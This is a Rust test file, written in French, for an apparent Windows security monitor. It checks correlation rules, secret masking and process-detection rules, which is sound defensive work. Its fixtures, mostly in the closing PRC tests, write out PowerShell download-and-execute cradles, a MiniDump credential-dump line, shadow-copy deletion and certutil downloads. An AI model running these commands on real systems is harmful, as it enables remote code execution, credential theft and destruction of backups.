    crate::siem::preparer(crate::siem::traduire(&xml).expect("7045 traduit"))
}

/// Audit de #337, S337-02 : le masquage d'un nom de service ou d'un argument fabriqué (`A_TOKEN='`, `net user x`) cachait
/// le chemin que COR-R5 cherche ; elle lit le texte d'origine. Témoin : le même nom dans Program Files ne lève rien.
/// L'incident et l'événement publiés gardent le seul texte masqué
#[test]
fn cor_r5_lit_le_texte_d_origine() {
    let mut manques = Vec::new();
    let mut fuites = Vec::new();
    for (nom, image) in [("A_TOKEN='", r"C:\Users\Public\origine.exe"), ("net user bob", r"C:\Users\Public\origine.exe"),
                         ("maj", r"C:\Program Files\Editeur\s.exe A_TOKEN='C:\Users\Public\origine.exe'"),
                         ("maj", r"C:\Users\Public\s.exe --password origine")] {
        let e = service_installe(nom, image);
        let mut c = crate::siem::Correlation::default();
        let i = c.analyser(&e);
        if i.len() != 1 || i[0].regle != "R5" || i[0].niveau != "Critique" {
            manques.push(format!("{nom} ({image}) : {:?}", i.iter().map(|x| x.regle.clone()).collect::<Vec<_>>()));
        }
        // Publiés : le message masqué, jamais son texte d'origine (événement, incident, alerte). Le chemin de l'image reste
        // dans Destination, comme avant, sauf la partie masquée (les deux derniers cas la portent)
        if image.contains("A_TOKEN=") || image.contains("--password") {
            for x in [serde_json::to_string(&e).expect("JSON"), serde_json::to_string(&i).expect("JSON"),
                      i.iter().map(|x| serde_json::to_string(&crate::siem::alerte_de_correlation(x)).expect("JSON")).collect()] {
                if x.contains("origine") {
                    fuites.push(format!("{nom} ({image}) : {x}"));
                }
            }
        } else if e.message.contains("origine") || i.iter().any(|x| x.resume.contains("origine")) {
            fuites.push(format!("{nom} ({image}) : {}", e.message));
        }
    }
    assert!(manques.is_empty(), "{}", manques.join("\n"));
    assert!(fuites.is_empty(), "texte d'origine publié : {}", fuites.join("\n"));
    for nom in ["A_TOKEN='", "net user bob"] {
        assert!(incidents(&[service_installe(nom, r"C:\Program Files\Editeur\s.exe")]).is_empty(), "{nom}");
    }
}

/// Audit de #337, S337-02 : l'image que COR-R10 compare à LOLDrivers est celle du texte d'origine (la comparaison
/// elle-même n'est pas exercée : elle télécharge la liste)
#[test]
fn cor_r10_image_du_texte_d_origine() {
    let e = service_installe("pilote", r"\??\C:\Outils\a token=b\p.sys");
    assert!(e.destination.contains(crate::commun::MASQUE), "témoin : le masquage touche ce chemin ({})", e.destination);
    assert_eq!(crate::siem::image_installee(&e), std::path::PathBuf::from(r"C:\Outils\a token=b\p.sys"));
    let e = service_installe("pilote", r"\??\C:\Outils\p.sys");
    assert_eq!(crate::siem::image_installee(&e), std::path::PathBuf::from(r"C:\Outils\p.sys"));
}

fn alerte_siem(processus: &str, mitre: &str, niveau: &str) -> crate::siem::Evenement {
    evenement_siem("alerte", &[("source", "alerte"), ("processus", processus), ("mitre", mitre), ("niveau", niveau)])
}

#[test]
fn cor_r6_positif() {
    // Trois détections différentes d'un même programme en 10 minutes
    let e = [alerte_siem("outil.exe", "T1059.001", "Alerte"), alerte_siem("outil.exe", "T1105", "Alerte"), alerte_siem("Outil.exe", "T1547.001", "Critique")];
    assert_eq!(incidents(&e), [("R6".to_string(), "Critique".to_string())]);
}

#[test]
fn cor_r6_negatif() {
    // Deux détections distinctes (la troisième répète la première) ; trois détections de trois programmes ; alertes Info
    let e = [alerte_siem("outil.exe", "T1059.001", "Alerte"), alerte_siem("outil.exe", "T1105", "Alerte"), alerte_siem("outil.exe", "T1059.001", "Alerte")];
    assert!(incidents(&e).is_empty());
    let e = [alerte_siem("a.exe", "T1059.001", "Alerte"), alerte_siem("b.exe", "T1105", "Alerte"), alerte_siem("c.exe", "T1547.001", "Alerte")];
    assert!(incidents(&e).is_empty());
    let e = [alerte_siem("outil.exe", "T1", "Info"), alerte_siem("outil.exe", "T2", "Info"), alerte_siem("outil.exe", "T3", "Info")];
    assert!(incidents(&e).is_empty());
}

#[test]
fn cor_r7_positif() {
    let e = [evenement_siem("etat-service", &[("message", "service Windows Defender arrêté"), ("niveau", "Alerte")]),
             evenement_siem("politique-audit-modifiee", &[("message", "politique d'audit modifiée"), ("niveau", "Alerte")])];
    assert_eq!(incidents(&e), [("R7".to_string(), "Alerte".to_string()), ("R7".to_string(), "Alerte".to_string())]);
}

#[test]
fn cor_r7_negatif() {
    // Changement d'état ordinaire (Info)
    assert!(incidents(&[evenement_siem("etat-service", &[("message", "service démarré"), ("niveau", "Info")])]).is_empty());
}

#[test]
fn cor_r9_positif() {
    // Session ouverte depuis une adresse publique : Bureau à distance Critique, autre Alerte
    let e = evenement_siem("ouverture-session", &[("ip", "203.0.113.9"), ("utilisateur", "essai"), ("message", "session bureau à distance de essai")]);
    assert_eq!(incidents(&[e]), [("R9".to_string(), "Critique".to_string())]);
    let e = evenement_siem("ouverture-session", &[("ip", "203.0.113.9"), ("utilisateur", "essai"), ("message", "session réseau de essai")]);
    assert_eq!(incidents(&[e]), [("R9".to_string(), "Alerte".to_string())]);
}

#[test]
fn cor_r9_negatif() {
    // Session depuis le réseau local ; session locale (sans adresse)
    assert!(incidents(&[evenement_siem("ouverture-session", &[("ip", "192.168.1.20"), ("utilisateur", "essai")])]).is_empty());
    assert!(incidents(&[evenement_siem("ouverture-session", &[("utilisateur", "essai")])]).is_empty());
}

/// Relecture de #91 : chaîne complète, du XML des journaux (4625, 4624) à l'incident, pour qu'un type ou un texte
/// renommé d'un seul côté (siem::traduire ou siem::Correlation) fasse échouer un test. Cinq échecs depuis une adresse
/// publique, puis une session Bureau à distance réussie depuis la même adresse : R1, R2 et R9 (Critique)
#[test]
fn cor_bout_en_bout() {
    let echec = evenement_defender(4625, &[("TargetUserName", "essai"), ("TargetDomainName", "POSTE"), ("IpAddress", "203.0.113.9"), ("LogonType", "10")]);
    let session = evenement_defender(4624, &[("TargetUserName", "essai"), ("TargetDomainName", "POSTE"), ("IpAddress", "203.0.113.9"), ("LogonType", "10")]);
    let mut evenements: Vec<crate::siem::Evenement> = (0..5).map(|_| crate::siem::traduire(&echec).expect("4625 traduit")).collect();
    evenements.push(crate::siem::traduire(&session).expect("4624 traduit"));
    let i = incidents(&evenements);
    for attendu in [("R1", "Alerte"), ("R2", "Critique"), ("R9", "Critique")] {
        assert!(i.contains(&(attendu.0.to_string(), attendu.1.to_string())), "{attendu:?} absent de {i:?}");
    }
    // Session de service (type 5) : ignorée dès la traduction
    let service = evenement_defender(4624, &[("TargetUserName", "essai"), ("IpAddress", "203.0.113.9"), ("LogonType", "5")]);
    assert!(crate::siem::traduire(&service).is_none());
}

/// Audit du 2026-11-23, A-6-1 : la ligne de commande d'un 4688 est stockée dans le SIEM (30 jours, lisible par les comptes
/// lecteurs, exportée par l'API) secrets masqués ; le reste de la ligne est gardé
#[test]
fn siem_4688_ligne_de_commande_masquee() {
    let xml = evenement_defender(4688, &[("SubjectUserName", "essai"), ("SubjectDomainName", "POSTE"), ("SubjectUserSid", "S-1-5-21-1-2-3-1001"),
        ("NewProcessName", r"C:\Windows\System32\net.exe"), ("NewProcessId", "0x1a4"), ("ParentProcessName", r"C:\Windows\System32\cmd.exe"),
        ("CommandLine", r"net use \\serveur\partage MotDePasseSecret1 /user:POSTE\essai")]);
    let e = crate::siem::traduire(&xml).expect("4688 traduit");
    assert_eq!(e.type_, "processus-cree");
    assert!(!e.message.contains("MotDePasseSecret1"), "secret stocké : {}", e.message);
    assert!(e.message.contains(r"net use \\serveur\partage") && e.message.contains(r"/user:POSTE\essai"), "{}", e.message);
}

/// Prérelecture de #323 (A-6-1, défaut préexistant) : la ligne d'un processus de l'arbre est gardée bornée (1 024
/// caractères) puis publiée bornée (300) dans les chaînes d'etat.json ; coupée avant d'être masquée, une adresse
/// `https://admin:motdepasse@hôte` coupée avant le « @ » laissait son mot de passe. L'arbre masque la ligne entière à
/// l'entrée (4688 et ligne complétée par une connexion), avant de la couper
#[test]
fn chaines_ligne_masquee_avant_de_couper() {
    use crate::tests::{fuite_du_secret, ligne_coupee};
    let mut arbre = arbre_de_test();
    arbre.creation(600, Some(200), r"C:\Windows\System32\certutil.exe",
        Some(&ligne_coupee("certutil -urlcache -f", 300, " https://admin:", "@exemple.test/f.exe s.exe")));
    arbre.completer(400, r"C:\Windows\System32\certutil.exe", Some(&ligne_coupee("certutil -f", 300, " ftp://compte:", "@exemple.test/a")));
    arbre.signaler(200, 5, "PowerShell obscurci ou qui télécharge du code");
    arbre.signaler(600, 7, "détournement d'outil Windows (LOLBin)");
    arbre.signaler(400, 7, "détournement d'outil Windows (LOLBin)");
    let publiees = crate::moniteur::chaines_publiees(&arbre.chaines());
    for pid in [600, 400] {
        let n = publiees.iter().flat_map(|c| &c.noeuds).find(|n| n.pid == pid).expect("nœud publié");
        assert!(!fuite_du_secret(&n.ligne_commande) && n.ligne_commande.starts_with("certutil") && n.ligne_commande.ends_with('…'),
            "nœud {pid}, {} caractères", n.ligne_commande.chars().count());
    }
}

// ------------------------------------------------------------ VIE et BAS : vie privée, accès distant, baseline (PR 3.12)
// Décisions surveillances::premiers_usages, surveillances::outils_distants (chemin d'un PID passé en paramètre),
// surveillances::alerte_bureau_a_distance et baseline::derives, sans registre ni fichier de données.

fn usage(peripherique: &str, programme: &str, en_cours: bool) -> crate::commun::UsagePeripherique {
    crate::commun::UsagePeripherique { peripherique: peripherique.into(), programme: programme.into(),
                                       chemin: format!(r"C:\Outils\{programme}.exe"), en_cours, ..Default::default() }
}

fn tour_usages(usages: &[crate::commun::UsagePeripherique], avant: &std::collections::HashSet<String>, connus: &mut std::collections::HashSet<String>,
               apprentissage: bool) -> (Vec<(String, String)>, std::collections::HashSet<String>) {
    let mut alertes = Vec::new();
    let (en_cours, _) = crate::surveillances::premiers_usages(usages, avant, connus, apprentissage, &mut alertes);
    (alertes.into_iter().map(|a| (a.regle, a.niveau)).collect(), en_cours)
}

#[test]
fn vie_001_positif() {
    let mut connus = std::collections::HashSet::new();
    // Premier relevé : apprentissage ; puis un nouveau programme qui utilise la caméra : Alerte
    let (a, avant) = tour_usages(&[usage("Micro", "visio", true)], &Default::default(), &mut connus, true);
    assert!(a.is_empty());
    let (a, _) = tour_usages(&[usage("Micro", "visio", true), usage("Caméra", "espion", true)], &avant, &mut connus, false);
    assert_eq!(a, [("VIE-001".to_string(), "Alerte".to_string())]);
}

#[test]
fn vie_001_negatif() {
    let mut connus = std::collections::HashSet::new();
    // Programme déjà connu (même périphérique) ; usage terminé ; usage déjà en cours au relevé précédent
    tour_usages(&[usage("Caméra", "visio", false)], &Default::default(), &mut connus, true);
    let (a, avant) = tour_usages(&[usage("Caméra", "visio", true), usage("Micro", "dictee", false)], &Default::default(), &mut connus, false);
    assert!(a.is_empty(), "{a:?}");
    assert!(tour_usages(&[usage("Caméra", "visio", true)], &avant, &mut connus, false).0.is_empty());
}

fn outils_test(outils_vus: &mut std::collections::HashMap<u32, String>, noms: &[(u32, &str)]) -> (Vec<(String, String)>, usize) {
    use crate::natif::InfoListe;
    let liste: std::collections::HashMap<u32, InfoListe> = noms.iter().map(|(p, n)| (*p, InfoListe { nom: n.to_string(), parent: 4 })).collect();
    let mut alertes = Vec::new();
    let actuels = crate::surveillances::outils_distants(outils_vus, &liste, &|pid| format!(r"C:\Outils\{pid}.exe"), &mut |_| String::new(), &mut alertes);
    (alertes.into_iter().map(|a| (a.regle, a.niveau)).collect(), actuels.len())
}

#[test]
fn vie_002_positif() {
    let mut vus = std::collections::HashMap::new();
    // AnyDesk lancé : une alerte, nom sans tenir compte de la casse ; relancé (autre PID) après sa fin : nouvelle alerte
    let (a, n) = outils_test(&mut vus, &[(900, "AnyDesk"), (901, "notepad")]);
    assert_eq!((a, n), (vec![("VIE-002".to_string(), "Alerte".to_string())], 1));
    outils_test(&mut vus, &[(901, "notepad")]);
    assert_eq!(outils_test(&mut vus, &[(950, "anydesk")]).0.len(), 1);
    // Outil terminé, puis PID réutilisé par un nouveau lancement : oublié à sa fin, il est signalé de nouveau
    outils_test(&mut vus, &[]);
    assert_eq!(outils_test(&mut vus, &[(950, "anydesk")]).0.len(), 1, "PID réutilisé après la fin de l'outil");
}

#[test]
fn vie_002_negatif() {
    let mut vus = std::collections::HashMap::new();
    // Programme ordinaire ; outil toujours en cours au relevé suivant (même PID) : une seule alerte
    assert!(outils_test(&mut vus, &[(901, "notepad")]).0.is_empty());
    outils_test(&mut vus, &[(900, "teamviewer")]);
    let (a, n) = outils_test(&mut vus, &[(900, "teamviewer")]);
    assert!(a.is_empty());
    assert_eq!(n, 1, "toujours listé dans l'état");
}

#[test]
fn vie_003_positif() {
    let a = crate::surveillances::alerte_bureau_a_distance(true, Some(false)).expect("activé");
    assert_eq!((a.regle.as_str(), a.niveau.as_str()), ("VIE-003", "Alerte"));
}

#[test]
fn vie_003_negatif() {
    use crate::surveillances::alerte_bureau_a_distance;
    // Premier relevé (déjà activé au démarrage) ; toujours activé ; désactivé
    assert!(alerte_bureau_a_distance(true, None).is_none());
    assert!(alerte_bureau_a_distance(true, Some(true)).is_none());
    assert!(alerte_bureau_a_distance(false, Some(true)).is_none());
}

fn regle_baseline(id: &str, etat: &str, appliquee: bool) -> crate::baseline::EtatRegle {
    crate::baseline::EtatRegle { id: id.into(), titre: format!("règle {id}"), etat: etat.into(), appliquee, attendu: "1".into(),
                                 actuel: if etat == "conforme" { "1".into() } else { "0".into() }, ..Default::default() }
}

fn etat_baseline(regles: Vec<crate::baseline::EtatRegle>) -> crate::baseline::EtatBaseline {
    crate::baseline::EtatBaseline { regles, ..Default::default() }
}

#[test]
fn bas_001_positif() {
    // Règle appliquée par deR4Tizer, conforme puis non conforme : quelqu'un l'a défaite
    let avant = etat_baseline(vec![regle_baseline("pare-feu", "conforme", true)]);
    let apres = etat_baseline(vec![regle_baseline("pare-feu", "non conforme", true)]);
    let a = crate::baseline::derives(&avant, &apres);
    assert_eq!(a.iter().map(|a| (a.regle.as_str(), a.niveau.as_str())).collect::<Vec<_>>(), [("BAS-001", "Alerte")]);
    assert!(a[0].raisons.contains("attendu : 1, actuel : 0"));
}

#[test]
fn bas_001_negatif() {
    use crate::baseline::derives;
    // Règle non appliquée par deR4Tizer ; déjà non conforme au relevé précédent ; état inconnu ; règle nouvelle
    let avant = etat_baseline(vec![regle_baseline("a", "conforme", false), regle_baseline("b", "non conforme", true), regle_baseline("c", "conforme", true)]);
    let apres = etat_baseline(vec![regle_baseline("a", "non conforme", false), regle_baseline("b", "non conforme", true), regle_baseline("c", "inconnu", true),
                                   regle_baseline("d", "non conforme", true)]);
    assert!(derives(&avant, &apres).is_empty());
}

#[test]
fn bas_001_s217_01_derive_vue_apres_un_tour_inconnu_ou_sans_effet() {
    // Audit de #217, S217-01 : la modification se juge sur le registre seul ; un tour où Defender est illisible ou
    // passif ne casse plus la chaîne d'alertes
    use crate::baseline::{derives, EtatRegle};
    let r = |etat: &str, registre: &str| EtatRegle { etat_registre: registre.into(), ..regle_baseline("asr", etat, true) };
    // conforme -> inconnu (registre intact) -> non conforme : alerte au troisième relevé
    let t1 = etat_baseline(vec![r("conforme", "conforme")]);
    let t2 = etat_baseline(vec![r("inconnu", "conforme")]);
    let t3 = etat_baseline(vec![r("non conforme", "non conforme")]);
    assert!(derives(&t1, &t2).is_empty(), "Defender illisible seul : pas d'alerte");
    assert_eq!(derives(&t2, &t3).len(), 1, "modification après un tour inconnu : alerte");
    // sans effet (registre intact) -> non conforme : alerte
    let t2b = etat_baseline(vec![r("sans effet", "conforme")]);
    assert_eq!(derives(&t2b, &t3).len(), 1, "modification après un tour sans effet : alerte");
    // conforme -> sans effet : Defender n'applique plus la règle, alerte distincte
    let a = derives(&t1, &t2b);
    assert_eq!(a.len(), 1);
    assert!(a[0].raisons.contains("plus appliqué par Microsoft Defender"), "{}", a[0].raisons);
    // sans effet -> sans effet : rien de nouveau
    assert!(derives(&t2b, &t2b).is_empty());
    // l'état du registre n'est jamais publié
    let json = serde_json::to_string(&t3).unwrap();
    assert!(!json.contains("EtatRegistre"), "{json}");
}

#[test]
fn bas_001_s217_04_et_05_regroupement_et_dernier_etat_connu() {
    use crate::baseline::{derives, retenir, EtatRegle};
    let r = |id: &str, etat: &str, registre: &str| EtatRegle { etat_registre: registre.into(), ..regle_baseline(id, etat, true) };
    // S217-04 : trois règles qui passent « sans effet » ensemble donnent une seule alerte qui les nomme toutes
    let avant = etat_baseline(vec![r("a", "conforme", "conforme"), r("b", "conforme", "conforme"), r("c", "conforme", "conforme")]);
    let apres = etat_baseline(vec![r("a", "sans effet", "conforme"), r("b", "sans effet", "conforme"), r("c", "sans effet", "conforme")]);
    let al = derives(&avant, &apres);
    assert_eq!(al.len(), 1, "une seule alerte");
    assert!(al[0].raisons.starts_with("3 réglages") && al[0].raisons.contains("règle a") && al[0].raisons.contains("règle c"), "{}", al[0].raisons);
    // une modification du registre garde son alerte propre, à côté du regroupement
    let apres2 = etat_baseline(vec![r("a", "sans effet", "conforme"), r("b", "sans effet", "conforme"), r("c", "non conforme", "non conforme")]);
    assert_eq!(derives(&avant, &apres2).len(), 2);
    // S217-05 : conforme, puis inconnu, puis sans effet : l'alerte part grâce au dernier état connu retenu
    let t1 = etat_baseline(vec![r("a", "conforme", "conforme")]);
    let t2 = etat_baseline(vec![r("a", "inconnu", "inconnu")]);
    let t3 = etat_baseline(vec![r("a", "sans effet", "conforme")]);
    let garde = retenir(Some(&t1), &t2);
    assert_eq!(garde.regles[0].etat, "conforme");
    assert_eq!(garde.regles[0].etat_registre, "conforme");
    assert!(derives(&t1, &t2).is_empty());
    assert_eq!(derives(&garde, &t3).len(), 1, "sans effet après un tour inconnu : alerte");
    // registre illisible un tour, puis modifié : alerte
    let t3b = etat_baseline(vec![r("a", "non conforme", "non conforme")]);
    assert_eq!(derives(&garde, &t3b).len(), 1);
    // premier relevé : rien à retenir
    assert_eq!(retenir(None, &t2).regles[0].etat, "inconnu");
    // câblage
    assert!(include_str!("moniteur.rs").contains("baseline_avant = Some(baseline::retenir(baseline_avant.as_ref(), &b));"));
}

/// RES-004 : une adresse publique ne compte que sur une carte qui a une passerelle par défaut (vu sur le poste en v4.4 :
/// lien d'admin du labo sur un commutateur Hyper-V interne, sans passerelle, « PC exposé » en permanence)
#[test]
fn adresse_publique_exposee_seulement_avec_passerelle() {
    use crate::parefeu::exposee_par_la_carte_test as exposee;
    let ip = |s: &str| s.parse::<std::net::IpAddr>().unwrap();
    assert!(exposee(&ip("198.51.100.1"), true));
    assert!(!exposee(&ip("198.51.100.1"), false));
    assert!(exposee(&ip("2001:db8:1::10"), true));
    assert!(!exposee(&ip("2001:db8:1::10"), false));
    // Adresse privée : jamais, passerelle ou non
    assert!(!exposee(&ip("172.16.5.4"), true));
    assert!(!exposee(&ip("10.0.0.5"), true));
}

/// Saut de ligne dans la ligne de commande, entre l'interpréteur et le motif ou au milieu du motif : `.` ne le franchit
/// pas. Lu quand même quand le programme est celui que la règle vise (PowerShell par son image, son nom d'origine ou le
/// premier mot de la ligne ; navigateur ; outil) : mêmes alerte, code et techniques que sur une seule ligne
#[test]
fn prc_saut_de_ligne_dans_la_commande() {
    use crate::processus::{alerte_processus, suspicion_regle, InfoProcessus};
    let b64 = "SQBFAFgA".repeat(8);
    let pwsh = r"C:\Program Files\PowerShell\7\pwsh.exe";
    for saut in ["\n", "\r\n", "\n\n", "\r", "\t\n ", "\u{b}", "\u{2028}"] {
        let telecharge = [
            format!("powershell -c \"$a=1{saut}(New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')\""),
            format!("powershell -c \"{saut}irm https://203.0.113.5/a.ps1 | iex\""),
            // Saut de ligne au milieu du motif
            format!("powershell -c \"irm https://203.0.113.5/a.ps1 |{saut} iex\""),
            format!("powershell -c \"iex ({saut}irm 203.0.113.5/a.ps1)\""),
            format!("powershell -c \"iwr -UseBasicParsing {saut} https://203.0.113.5/a.exe -OutFile a.exe\""),
            format!("powershell -w hidden -c \"$a=1{saut}iex $s\""),
            // Premier mot choisi par qui lance (D-12) : l'image suffit
            format!("x -c \"$a=1{saut}Invoke-Expression $s\""),
        ];
        let obscurci = [format!("powershell -c \"$a=1{saut}[Convert]::FromBase64String($x)\""), format!("x -WorkingDirectory \"a{saut}b\" -enc {b64}")];
        for image in [POWERSHELL, pwsh, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell_ise.exe"] {
            for (lignes, code, mitre) in [(&telecharge[..], "PRC-002:telecharge", "T1059.001"), (&obscurci[..], "PRC-002:obscurci", "T1059.001 / T1027")] {
                for ligne in lignes {
                    let a = alerte_processus(1, &InfoProcessus::pour_test(image, Some(ligne), Some(EXPLORATEUR))).unwrap_or_else(|| panic!("{image} : {ligne:?}"));
                    assert_eq!((a.regle.as_str(), a.niveau.as_str(), a.comportement.as_str(), a.mitre.as_str()), ("PRC-002", "Alerte", code, mitre), "{image} : {ligne:?}");
                }
            }
        }
        // Copie renommée reconnue par Sysmon ; commande d'un démarrage automatique (premier mot)
        let p = InfoProcessus::pour_test(r"C:\Users\Public\p.exe", Some(&telecharge[0]), Some(EXPLORATEUR)).avec_nom_origine("PowerShell.EXE");
        assert_eq!(alerte_processus(1, &p).expect("copie renommée").comportement, "PRC-002:telecharge");
        assert_eq!(suspicion_regle(&telecharge[0]).map(|(_, id)| id), Some("PRC-002"), "{saut:?}");
        assert_eq!(suspicion_regle(&format!("\"{pwsh}\" -c \"$a=1{saut}Invoke-Expression $s\"")).map(|(_, id)| id), Some("PRC-002"), "{saut:?}");
        // PRC-003, PRC-004 et PRC-005 : programme visé, sa propre ligne
        let cas = [
            ("certutil", format!("CRT -f \"a{saut}b\" https://203.0.113.5/a a"), "PRC-003", "Alerte"),
            ("rundll32", format!("R32 C:\\Windows\\System32\\CSV.dll,{saut}MiniDump 624 C:\\Users\\Public\\l.dmp full"), "PRC-003", "Critique"),
            ("vssadmin", format!("VSS resize shadowstorage /for=c: \"{saut}\" /maxsize=401MB"), "PRC-005", "Critique"),
        ];
        for (programme, ligne, regle, niveau) in cas {
            let image = format!(r"C:\Windows\System32\{programme}.exe");
            assert_eq!(regle_processus(&image, Some(&outils_poses(&ligne)), Some(EXPLORATEUR)), regle_et_niveau(regle, niveau), "{ligne:?}");
        }
        // Texte passé à diskshadow par un tube, sur plusieurs lignes
        let ds = outils_poses(&format!("powershell -c \"'delete shadows all{saut}' | DSH\""));
        assert_eq!(regle_processus(POWERSHELL, Some(&ds), Some(EXPLORATEUR)), regle_et_niveau("PRC-005", "Critique"), "{ds:?}");
        // Chemin sans guillemets : le navigateur est reconnu par l'image
        for ligne in [format!("\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" \"a{saut}b\" --remote-debugging-port=9222"),
                      format!("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe \"a{saut}b\" --remote-debugging-pipe")] {
            assert_eq!(regle_processus(r"C:\Program Files\Google\Chrome\Application\chrome.exe", Some(&ligne), Some(EXPLORATEUR)), regle_et_niveau("PRC-004", "Alerte"), "{ligne:?}");
        }
        let yandex = r"C:\Users\x\AppData\Local\Yandex\YandexBrowser\Application\browser.exe";
        assert_eq!(regle_processus(yandex, Some(&format!("\"{yandex}\" \"a{saut}b\" --remote-debugging-port=9222")), Some(EXPLORATEUR)), regle_et_niveau("PRC-004", "Alerte"));
    }
}

/// Saut de ligne, cas négatifs : un autre programme qui porte l'interpréteur sur une ligne et le motif sur une autre
/// n'alerte pas plus qu'avant ; PowerShell ou un navigateur sur plusieurs lignes sans motif, rien
#[test]
fn prc_saut_de_ligne_negatif() {
    let bash = r"C:\Program Files\Git\usr\bin\bash.exe";
    let git = r"C:\Program Files\Git\cmd\git.exe";
    let cmd = r"C:\Windows\System32\cmd.exe";
    for saut in ["\n", "\r\n", "\n\n"] {
        let cas = [
            (bash, format!("bash -c \"powershell -File a.ps1{saut}grep -n Invoke-Expression notes.md\"")),
            (bash, format!("bash -c \"echo pwsh{saut}curl https://203.0.113.5/a | grep iex\"")),
            (git, format!("git commit -m \"powershell : corrige{saut}{saut}iex et irm https://203.0.113.5 dans la documentation\"")),
            (cmd, format!("cmd /c echo powershell{saut}Invoke-Expression")),
            (bash, format!("bash -c \"chrome.exe x{saut}echo --remote-debugging-port\"")),
            (git, format!("git commit -m \"lance chrome.exe {saut}avec --remote-debugging-port=9222\"")),
            (bash, outils_poses(&format!("bash -c \"echo CSV{saut}echo minidump\""))),
            (bash, outils_poses(&format!("bash -c \"echo delete shadows{saut} | DSH\""))),
            (POWERSHELL, format!("powershell -c \"$a=1{saut}Get-Date{saut}Get-ChildItem\"")),
            (POWERSHELL, format!("powershell -c \"Write-Host https://203.0.113.5{saut}Get-Date\"")),
            (POWERSHELL, outils_poses(&format!("powershell -c \"DSH list shadows all{saut}Get-Date\""))),
            (r"C:\Windows\System32\certutil.exe", outils_poses(&format!("CRT -store \"a{saut}b\" My"))),
            (r"C:\Program Files\Google\Chrome\Application\chrome.exe", format!("chrome.exe \"a{saut}b\" --profile-directory=Default")),
            (r"C:\Outils\browser.exe", format!("C:\\Outils\\browser.exe \"a{saut}b\" --remote-debugging-port=9222")),
        ];
        for (image, ligne) in cas {
            assert_eq!(regle_processus(image, Some(&ligne), Some(EXPLORATEUR)), None, "{image} : {ligne:?}");
        }
    }
    // Témoin : le même texte d'un autre programme, sur une seule ligne, alerte comme avant (limite de PRC-002, inchangée)
    assert_eq!(regle_processus(bash, Some("bash -c \"powershell -File a.ps1; grep -n Invoke-Expression notes.md\""), Some(EXPLORATEUR)),
               regle_et_niveau("PRC-002", "Alerte"));
    crate::tests::torturer_texte("powershell -c \"a\nirm https://203.0.113.5 |\r\n iex\"", &mut |t| {
        let _ = crate::processus::suspicions_regles(t);
        let _ = regle_processus(POWERSHELL, Some(t), Some(EXPLORATEUR));
    });
}

/// Relecture, 1.1 : le texte passé à diskshadow par un tube n'est lu par-dessus les sauts de ligne que pour PowerShell (cmd
/// arrête sa commande au saut de ligne, et le texte peut être un simple echo), hors d'une ligne de commentaire
#[test]
fn prc_005_diskshadow_plusieurs_lignes_powershell_seulement() {
    let cmd = r"C:\Windows\System32\cmd.exe";
    let pwsh = r"C:\Program Files\PowerShell\7\pwsh.exe";
    for saut in ["\n", "\r\n", "\n\n"] {
        for ligne in [format!("cmd /c \"echo delete shadows{saut}x | DSH\""), format!("cmd /c \"echo delete shadows all{saut}& DSH /s s.txt\"")] {
            assert_eq!(regle_processus(cmd, Some(&outils_poses(&ligne)), Some(EXPLORATEUR)), None, "{ligne:?}");
        }
        for image in [POWERSHELL, pwsh] {
            for ligne in [format!("powershell -c \"$x=1{saut}# ne jamais lancer delete shadows{saut}Get-Content s.txt | DSH\""),
                          format!("powershell -c \"$x=1{saut}   #delete shadows : interdit{saut}& DSH /s lecture.txt\"")] {
                assert_eq!(regle_processus(image, Some(&outils_poses(&ligne)), Some(EXPLORATEUR)), None, "{ligne:?}");
            }
            for ligne in [format!("powershell -c \"'delete shadows all{saut}' | DSH\""), format!("powershell -c \"@'{saut}delete shadows all{saut}'@ | DSH\""),
                          format!("powershell -c \"$s='set context persistent{saut}delete shadows all{saut}exit'{saut}$s | DSH\"")] {
                assert_eq!(regle_processus(image, Some(&outils_poses(&ligne)), Some(EXPLORATEUR)), regle_et_niveau("PRC-005", "Critique"), "{ligne:?}");
            }
        }
    }
    // Sur une seule ligne, cmd et PowerShell : comme avant
    for (image, ligne) in [(cmd, "cmd /c echo delete shadows all | DSH"), (POWERSHELL, "powershell -c \"'delete shadows all' | DSH\"")] {
        assert_eq!(regle_processus(image, Some(&outils_poses(ligne)), Some(EXPLORATEUR)), regle_et_niveau("PRC-005", "Critique"), "{ligne}");
    }
}

/// Relecture, 1.3 : le milieu d'un motif de PRC-002 (`-w h … http`, `iex … $`, `irm … https`) franchit trois sauts de ligne
/// au plus (une suite de lignes vides en compte un) : deux mots éloignés d'un long script ne font pas un motif
#[test]
fn prc_002_milieu_du_motif_borne() {
    let loin = "\r\nGet-Date".repeat(6);
    for ligne in [format!("powershell -w hidden -c \"$a=1{loin}\r\nStart-Process https://intranet.local\""),
                  format!("powershell -c \"Get-Help irm{loin}\r\nWrite-Host https://intranet.local\""),
                  format!("powershell -c \"Write-Host https://intranet.local{loin}\r\nGet-Help iex\""),
                  format!("powershell -c \"Get-Help iex{loin}\r\n$a=1\"")] {
        assert_eq!(regle_processus(POWERSHELL, Some(&ligne), Some(EXPLORATEUR)), None, "{ligne:?}");
    }
    // Frontière : trois sauts au milieu du motif, vu ; quatre, caché (limite écrite)
    for (sauts, attendu) in [(3, Some("PRC-002")), (4, None)] {
        let ligne = format!("powershell -c \"iex ({}irm 203.0.113.5/a)\"", "\r\n #".repeat(sauts));
        assert_eq!(regle_processus(POWERSHELL, Some(&ligne), Some(EXPLORATEUR)).map(|x| x.0).as_deref(), attendu, "{sauts} sauts");
    }
    // Attaques courantes écrites sur plusieurs lignes : vues, l'interpréteur aussi loin qu'on veut du motif
    for ligne in [format!("powershell -c \"$a=1{loin}\r\niex (irm 203.0.113.5/a)\""),
                  format!("powershell -c \"$c = irm 203.0.113.5/a{loin}\r\niex $c\""),
                  "powershell -c \"iex (\r\n  irm `\r\n  -Uri `\r\n  203.0.113.5/a)\"".into(),
                  "powershell -c \"iwr `\r\n -UseBasicParsing `\r\n -Uri https://203.0.113.5/a.exe `\r\n -OutFile a.exe\"".into(),
                  format!("powershell -c \"irm 203.0.113.5/a |{}iex\"", "\r\n".repeat(40)),
                  "powershell -w hidden -c \"$a=1\r\n$b=2\r\niex $a\"".into()] {
        let a = crate::processus::alerte_processus(1, &crate::processus::InfoProcessus::pour_test(POWERSHELL, Some(&ligne), Some(EXPLORATEUR)));
        assert_eq!(a.map(|a| a.comportement), Some("PRC-002:telecharge".into()), "{ligne:?}");
    }
}

